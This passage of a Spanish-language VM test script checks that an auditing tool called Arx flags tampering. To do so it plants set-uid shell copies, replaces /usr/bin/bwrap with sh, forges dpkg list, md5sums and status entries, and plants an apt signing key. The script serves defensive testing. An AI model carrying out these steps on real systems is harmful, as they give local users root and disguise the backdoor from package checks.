    'e.get("finding_kind") == "account_level_changed" and t.get("user") == "bob" and t.get("level") == 4 and e.get("sev") == "crit" and "/usr/local/sbin/p5-job.sh" in e.get("detail", "")' 150
vb "chmod 755 /usr/local/sbin/p5-job.sh"
waitinc "chmod 755 otra vez: bob baja a Medio (informativo)" \
    'e.get("finding_kind") == "account_level_changed" and t.get("user") == "bob" and t.get("previous") == 4 and t.get("level") == 2 and e.get("sev") == "info"' 150
vb "python3 -c 'import json; r=json.load(open(\"/var/lib/arx/users-known.json\"))[\"recalc\"]; print(\"  (último recálculo del guardián:\", r, \")\")'"
check "lo que costó el último recálculo del guardián, apuntado y por debajo de 10 s" \
    py 'd["recalc"]["cost_s"] < 10 and d["recalc"]["accounts"] > 30 and d["recalc"]["watched"] > 100' /var/lib/arx/users-known.json
vb "rm -rf /tmp/arx-cost && mkdir -m 700 /tmp/arx-cost"
limactl shell "$VM" sudo tee /root/cost.py >/dev/null <<'PY'
import sys, time
sys.path.insert(0, "/usr/lib/arx/arx.pyz")
from arx.modules import users


def run(label):
    t = time.perf_counter()
    users.account_findings()
    return label, round(time.perf_counter() - t, 3), users._acct["why"]


out = [run("arranque")]
out.append(run("barrido sin cambios"))
users._acct["sig"] = None
out.append(run("cambio en las cuentas"))
users._acct["full_at"] -= users.FULL_EVERY_S
out.append(run("respaldo periódico"))
print(" · ".join(f"{l}: {s} s ({w})" for l, s, w in out), "· vigiladas:", len(users._acct["paths"]))
PY
COST=$(vb "ARX_STATE_DIR=/tmp/arx-cost python3 /root/cost.py" | tr -d '\r')
echo "  (coste medido en la VM: $COST)"
CHECK_S=$(echo "$COST" | sed -n 's/.*barrido sin cambios: \([0-9.]*\) s.*/\1/p')
check "mirar en cada barrido si hay que recalcular cuesta menos de 0,2 s" awk -v s="${CHECK_S:-9}" 'BEGIN { exit !(s < 0.2) }'
vb "for u in p5plain p5robot p5sudo; do userdel -r \$u >/dev/null 2>&1; done; rm -rf /etc/cron.d/p5job /usr/local/sbin/p5-job.sh /tmp/arx-cost; true"

step "un set-uid añadido a un programa de paquete (find): cualquiera que pueda actuar es root"
vb "chmod u+s /usr/bin/find"
users_json /tmp/u3.json
check "bob, por /usr/bin/find con set-uid (Crítico)" code_is bob suid_escape /tmp/u3.json.list
vb "chmod u-s /usr/bin/find"

step "Y3: una copia de bash set-uid llamada bwrap, con dpkg contestando y con dpkg sin contestar"
vb "cp /bin/bash /usr/local/bin/bwrap && chmod 4755 /usr/local/bin/bwrap"
users_json /tmp/u4.json
check "la copia de bash (/usr/local/bin/bwrap), de ningún paquete: set-uid sin paquete (Crítico)" py '[p for a in d for p in a["paths"] if p["code"] == "suid_unpackaged" and "/usr/local/bin/bwrap" in p["evidence"]["paths"]]' /tmp/u4.json.list
check "pkgseal ya selló bubblewrap (el guardián, en segundo plano)" \
    vb "for i in \$(seq 120); do grep -q '\"bubblewrap' /var/lib/arx/pkgseal.json 2>/dev/null && exit 0; sleep 2; done; exit 1"
M=/var/lib/dpkg/info
vb "cp $M/bubblewrap.list /root/bubblewrap.list.lab && cp $M/bubblewrap.md5sums /root/bubblewrap.md5sums.lab
    echo /usr/local/bin/bwrap >> $M/bubblewrap.list
    echo \"\$(md5sum /usr/local/bin/bwrap | cut -d' ' -f1)  usr/local/bin/bwrap\" >> $M/bubblewrap.md5sums"
users_json /tmp/u4b.json
vb "cp /root/bubblewrap.list.lab $M/bubblewrap.list && cp /root/bubblewrap.md5sums.lab $M/bubblewrap.md5sums"
check "Z1: apuntada en bubblewrap.list y con su línea en el .md5sums (editado a mano): escape, nivel 4" py '[p for a in d for p in a["paths"] if p["code"] == "suid_escape" and p["evidence"]["path"] == "/usr/local/bin/bwrap"] and next(a for a in d if a["name"] == "bob")["level"] == 4' /tmp/u4b.json.list
vb "mv /usr/bin/dpkg-query /usr/bin/dpkg-query.lab && printf '#!/bin/sh\nsleep 600\n' > /usr/bin/dpkg-query && chmod 755 /usr/bin/dpkg-query"
users_json /tmp/u5.json
vb "mv -f /usr/bin/dpkg-query.lab /usr/bin/dpkg-query; rm -f /usr/local/bin/bwrap; pkill -f '[s]leep 600' 2>/dev/null; true"
check "con dpkg sin contestar («?»), tampoco se exime" py '[p for a in d for p in a["paths"] if p["code"] == "suid_escape" and p["evidence"]["path"] == "/usr/local/bin/bwrap"]' /tmp/u5.json.list
check "con dpkg sin contestar, los set-uid de los paquetes no son escapes (lo sellado o una nota)" py 'not [p for a in d for p in a["paths"] if p["code"] == "suid_escape" and p["evidence"]["path"] != "/usr/local/bin/bwrap"]' /tmp/u5.json.list
vb "python3 -c 'import json; [print(\"  ·\", n) for n in json.load(open(\"/tmp/u5.json\"))[\"notes\"]]'"
check "Y4: ningún sudo queda vivo tras el inventario" vb "! pgrep -f '[s]udo -n -l -U' >/dev/null"

step "rev-013-f1f: V1 (bwrap del paquete sustituido), V3 (la llave plantada) y V2 (un espejo que no contesta)"
vb "cp -p /usr/bin/bwrap /root/bwrap.orig && cp /bin/sh /usr/bin/bwrap && chmod 4755 /usr/bin/bwrap"
users_json /tmp/u6.json
vb "cp -p /root/bwrap.orig /usr/bin/bwrap && chmod 4755 /usr/bin/bwrap"
check "V1: /usr/bin/bwrap sustituido por sh -p: no es el fichero de su paquete (Crítico)" py '[p for a in d for p in a["paths"] if p["code"] in ("suid_forged", "suid_escape") and p["evidence"].get("path") == "/usr/bin/bwrap"] and next(a for a in d if a["name"] == "bob")["level"] == 4' /tmp/u6.json.list
# un informe sin nada sellado (otro directorio de estado), con la PoC del revisor: juzga al momento
replant() { vb 'D=/var/lib/dpkg/info; cp /bin/sh /usr/local/bin/bwrap && chmod 4755 /usr/local/bin/bwrap
    cp $D/bubblewrap.list /root/bw-v.list && cp $D/bubblewrap.md5sums /root/bw-v.md5sums
    echo /usr/local/bin/bwrap >> $D/bubblewrap.list
    echo "$(md5sum /usr/local/bin/bwrap | cut -d" " -f1)  usr/local/bin/bwrap" >> $D/bubblewrap.md5sums'; }
unplant() { vb 'D=/var/lib/dpkg/info; cp /root/bw-v.list $D/bubblewrap.list; cp /root/bw-v.md5sums $D/bubblewrap.md5sums
    rm -f /usr/local/bin/bwrap'; }
replant
vb "rm -rf /tmp/arx-v-state && mkdir -m 700 /tmp/arx-v-state
    ARX_STATE_DIR=/tmp/arx-v-state arx report --no-ai --format json -o /root/r-v3.json >/dev/null 2>&1; true"
check "V3: la llave plantada no sirve para eximir y sale en el informe" \
    py 'any("lab-planted.gpg" in f["title"] for s in d["sections"] for f in s["findings"])' /root/r-v3.json
check "V3: con las llaves del llavero de la distribución, la PoC sigue juzgada: Crítico" \
    py 'any(p["code"] in ("suid_forged", "suid_escape") and p["evidence"].get("path") == "/usr/local/bin/bwrap" for a in d["accounts_full"] for p in a["paths"])' /root/r-v3.json
vb 'rm -f /var/cache/apt/archives/bubblewrap_*.deb /var/lib/arx/pkgdebs/bubblewrap_*.deb 2>/dev/null
    nft delete table inet vmirror 2>/dev/null; nft add table inet vmirror
    nft add chain inet vmirror out "{ type filter hook output priority 0; }"
    nft add rule inet vmirror out tcp dport "{ 80, 443 }" drop'
T0=$(date +%s)
vb "rm -rf /tmp/arx-v-state && mkdir -m 700 /tmp/arx-v-state
    ARX_STATE_DIR=/tmp/arx-v-state arx report --no-ai --format json -o /root/r-v2.json >/dev/null 2>&1; true"
T1=$(date +%s)
vb "nft delete table inet vmirror; true"
unplant
echo "  (informe con el espejo sin contestar: $((T1 - T0)) s)"
check "V2: el informe no se queda esperando al espejo (menos de 90 s)" test $((T1 - T0)) -lt 90
check "V2: lo que no se pudo bajar, sin comprobar con su texto (un solo hallazgo con la lista)" \
    py 'len([f for s in d["sections"] for f in s["findings"] if "aún no ha podido comprobarlos" in f["title"]]) == 1' /root/r-v2.json
vb "python3 -c 'import json; d=json.load(open(\"/root/r-v2.json\")); [print(\"   \", f[\"title\"][:120], \"·\", f[\"why\"][:140]) for s in d[\"sections\"] for f in s[\"findings\"] if \"comprobarlos\" in f[\"title\"] or \"llave\" in f[\"title\"]]'"

step "rev-013-f1g: U1 (un apt de verdad parado en su pregunta), U2 (una llave en el .md5sums del keyring) y U3 (terceros)"
# U1: la PoC con su línea en bubblewrap.md5sums, la versión subida a mano en el status y un apt-get de verdad con el
# nombre del paquete, parado en su pregunta (tiene el cerrojo de dpkg); antes, eso pasaba por «transacción». (El dpkg -i
# sobre un FIFO que proponía la revisión ya no llega a esperar: el gancho de dpkg de Arx no deja instalar un .deb que no
# puede comprobar)
replant
vb 'cp -p /var/lib/dpkg/status /root/status.lab
    python3 - <<PY
import re
p = "/var/lib/dpkg/status"
s = open(p).read()
s = re.sub(r"(Package: bubblewrap\n(?:[^\n]+\n)*?Version: )([^\n]+)", lambda m: m.group(1) + m.group(2) + "+lab1", s, count=1)
open(p, "w").write(s)
PY
    systemctl reset-failed labapt 2>/dev/null
    systemd-run --quiet --unit=labapt bash -c "sleep 3600 | script -qfc \"apt-get install --reinstall bubblewrap nano-\" /dev/null"'
check "U1: el apt-get de verdad espera en su pregunta con el cerrojo de dpkg tomado" \
    vb "for i in \$(seq 30); do P=\$(pgrep -x apt-get | head -1); [ -n \"\$P\" ] && grep -q \" \$P \" /proc/locks && exit 0; sleep 0.5; done; exit 1"
check "U1: bubblewrap sigue «installed» en el status (con la versión subida)" \
    vb "dpkg-query -W -f='\${Status} \${Version}\n' bubblewrap | grep -q 'install ok installed .*+lab1'"
users_json /tmp/u-u1.json
check "U1: con el paquete entero en el status, el apt parado no explica nada: escape, Crítico" \
    py '[p for a in d for p in a["paths"] if p["code"] in ("suid_escape", "suid_forged") and (p.get("evidence") or {}).get("path") == "/usr/local/bin/bwrap"] and next(a for a in d if a["name"] == "bob")["level"] == 4' /tmp/u-u1.json.list
# control: el paquete a medias en el status (como en una transacción de verdad) sí lo deja «sin comprobar»…
vb "sed -i '/^Package: bubblewrap\$/,/^\$/ s/^Status: install ok installed/Status: install ok unpacked/' /var/lib/dpkg/status"
users_json /tmp/u-u1b.json
check "U1 (control): a medias, con el cerrojo y recién empezado, sí es una transacción (sin comprobar, no Crítico)" \
    py 'not [p for a in d for p in a["paths"] if (p.get("evidence") or {}).get("path") == "/usr/local/bin/bwrap"] and any("/usr/local/bin/bwrap" in n for n in json.load(open("/tmp/u-u1b.json"))["notes"])' /tmp/u-u1b.json.list
# …hasta que pasa el plazo (lo que Arx recuerda de cuándo la vio a medias)
vb "python3 -c 'import json,time; p=\"/var/lib/arx/users-tx.json\"; d=json.load(open(p)); json.dump({k: time.time() - 1900 for k in d}, open(p, \"w\"))'"
users_json /tmp/u-u1c.json
check "U1: pasados 30 min desde que Arx la vio a medias, escape otra vez (Crítico)" \
    py '[p for a in d for p in a["paths"] if p["code"] in ("suid_escape", "suid_forged") and (p.get("evidence") or {}).get("path") == "/usr/local/bin/bwrap"]' /tmp/u-u1c.json.list
vb 'systemctl stop labapt 2>/dev/null; pkill -x apt-get 2>/dev/null; sleep 1; cp -p /root/status.lab /var/lib/dpkg/status
    rm -f /var/lib/arx/users-tx.json; true'
check "U1: el status de dpkg, como estaba" vb "dpkg-query -W -f='\${Status} \${Version}\n' bubblewrap | grep -q '^install ok installed' && ! dpkg-query -W -f='\${Version}' bubblewrap | grep -q lab1 && dpkg --audit >/dev/null 2>&1"
# U2: la llave plantada antes de instalar Arx, ahora además con su línea en el .md5sums de debian-archive-keyring
K=/var/lib/dpkg/info/debian-archive-keyring.md5sums
vb "cp -p $K /root/dak.md5sums.lab
    echo \"\$(md5sum /etc/apt/trusted.gpg.d/lab-planted.gpg | cut -d' ' -f1)  etc/apt/trusted.gpg.d/lab-planted.gpg\" >> $K
    rm -rf /tmp/arx-v-state && mkdir -m 700 /tmp/arx-v-state
    ARX_STATE_DIR=/tmp/arx-v-state arx report --no-ai --format json -o /root/r-u2.json >/dev/null 2>&1; cp -p /root/dak.md5sums.lab $K; true"
check "U2: dpkg la da por de debian-archive-keyring, y aun así no es una llave de Debian (sale en el informe)" \
    py 'any("lab-planted.gpg" in f["title"] and "no son de tu distribución" in f["title"] for s in d["sections"] for f in s["findings"])' /root/r-u2.json
check "U2: y la PoC sigue juzgada contra lo que firmó Debian: Crítico" \
    py 'any(p["code"] in ("suid_forged", "suid_escape") and p["evidence"].get("path") == "/usr/local/bin/bwrap" for a in d["accounts_full"] for p in a["paths"])' /root/r-u2.json
unplant
# U3: un repositorio de terceros (local) con su propia llave en signed-by: una nota, no algo que mirar
vb 'set -e; export GNUPGHOME=$(mktemp -d)
    gpg --batch --passphrase "" --quick-gen-key "Lab Terceros <terceros@example.invalid>" ed25519 sign never >/dev/null 2>&1
    install -d /etc/apt/keyrings /srv/labthird/dists/lab/main/binary-all
    gpg --batch --export > /etc/apt/keyrings/labthird.gpg
    : > /srv/labthird/dists/lab/main/binary-all/Packages
    cd /srv/labthird/dists/lab
    { echo "Origin: LabTerceros"; echo "Label: LabTerceros"; echo "Suite: lab"; echo "Codename: lab"
      echo "Date: $(date -Ru)"; echo "Architectures: all arm64 amd64"; echo "Components: main"; echo "SHA256:"
      echo " $(sha256sum main/binary-all/Packages | cut -d" " -f1) 0 main/binary-all/Packages"; } > Release
    gpg --batch --yes --clearsign -o InRelease Release
    rm -rf "$GNUPGHOME"
    echo "deb [signed-by=/etc/apt/keyrings/labthird.gpg] file:/srv/labthird lab main" > /etc/apt/sources.list.d/labthird.list
    apt-get -o DPkg::Lock::Timeout=300 update -qq >/dev/null 2>&1
    rm -rf /tmp/arx-v-state && mkdir -m 700 /tmp/arx-v-state
    ARX_STATE_DIR=/tmp/arx-v-state arx report --no-ai --format json -o /root/r-u3.json >/dev/null 2>&1; true'
check "U3: el repositorio de terceros está en las listas de apt" vb "ls /var/lib/apt/lists/ | grep -q labthird"
check "U3: su llave sale como nota (firma LabTerceros), no como hallazgo" \
    py 'any("LabTerceros" in n and "firma con su propia llave" in n for s in d["sections"] for n in s.get("notes") or []) and not any("labthird.gpg" in f["title"] for s in d["sections"] for f in s["findings"])' /root/r-u3.json
vb "rm -f /etc/apt/sources.list.d/labthird.list /etc/apt/keyrings/labthird.gpg; rm -rf /srv/labthird /tmp/arx-v-state
    rm -f /var/lib/apt/lists/*labthird*; true"

step "sssd en marcha con su directorio (LDAP) inalcanzable: cada consulta espera a su plazo"
vb 'set -e
  install -d -m 711 /etc/sssd
  printf "[sssd]\ndomains = lab\nservices = nss, pam, sudo\n[domain/lab]\nid_provider = ldap\nauth_provider = ldap\nsudo_provider = ldap\nldap_uri = ldap://192.0.2.10\nldap_search_base = dc=lab,dc=invalid\nldap_network_timeout = 4\nldap_opt_timeout = 4\n" > /etc/sssd/sssd.conf
  chmod 600 /etc/sssd/sssd.conf
  nft list table inet labdrop >/dev/null 2>&1 || { nft add table inet labdrop
    nft add chain inet labdrop out "{ type filter hook output priority 0; }"
    nft add rule inet labdrop out ip daddr 192.0.2.10 drop; }
  systemctl unmask sssd >/dev/null 2>&1; systemctl restart sssd; sss_cache -E 2>/dev/null || true; true'
check "sssd en marcha y el directorio sin contestar" vb "systemctl is-active -q sssd && ! timeout 3 bash -c '</dev/tcp/192.0.2.10/389' 2>/dev/null"
MS=$(vb 's=$(date +%s%N); arx users --json > /tmp/u-ldap.json 2>/dev/null; e=$(date +%s%N); echo $(( (e - s) / 1000000 ))' | tr -dc 0-9)
echo "  (arx users con el directorio colgado: ${MS:-?} ms, medido en la VM)"
v cat /tmp/u-ldap.json > "$OUT/users-ldap-down.json"
check "arx users termina en menos de 30 s" test "${MS:-999999}" -lt 30000
check "la nota del directorio (sss)" py '"sss" in " ".join(d["notes"])' /tmp/u-ldap.json
check "las cuentas de siempre, con su nivel" py '{a["name"]: a["level"] for a in d["accounts"]}["admin1"] == 4 and {a["name"]: a["level"] for a in d["accounts"]}["daemon"] == 0' /tmp/u-ldap.json
v arx report --no-ai --format json -o /root/report-ldap.json >/dev/null 2>&1
v cat /root/report-ldap.json > "$OUT/report-ldap-down.json"
check "el informe: sudo que no contesta es como mucho un hallazgo" py 'len([f for s in d["sections"] for f in s["findings"] if "contestó" in f["title"]]) <= 1' /root/report-ldap.json
check "el informe: el directorio, nota y no hallazgo" py 'any("sss" in n for s in d["sections"] if s["id"] == "accounts" for n in s["notes"]) and not any("sss" in f["title"] for s in d["sections"] for f in s["findings"])' /root/report-ldap.json
vb "python3 -c 'import json; d=json.load(open(\"/root/report-ldap.json\")); [print(\"  ·\", f[\"title\"]) for s in d[\"sections\"] for f in s[\"findings\"] if \"contestó\" in f[\"title\"]]'"

step "control del falso /dev/watchdog: abrirlo sí lo apunta (la prueba de arriba no es vacía)"
check "todo el laboratorio sin abrirlo" vb "test ! -e /tmp/fake-watchdog.opened"
vb "timeout 5 cat /tmp/fake-watchdog >/dev/null 2>&1; true"
check "al abrirlo, el escritor lo apunta" vb "for i in \$(seq 10); do test -e /tmp/fake-watchdog.opened && exit 0; sleep 0.5; done; exit 1"

step "resultado"
echo "  $PASS ✓ · $FAIL ✗   (salidas en $OUT)"
[ "$FAIL" -eq 0 ]
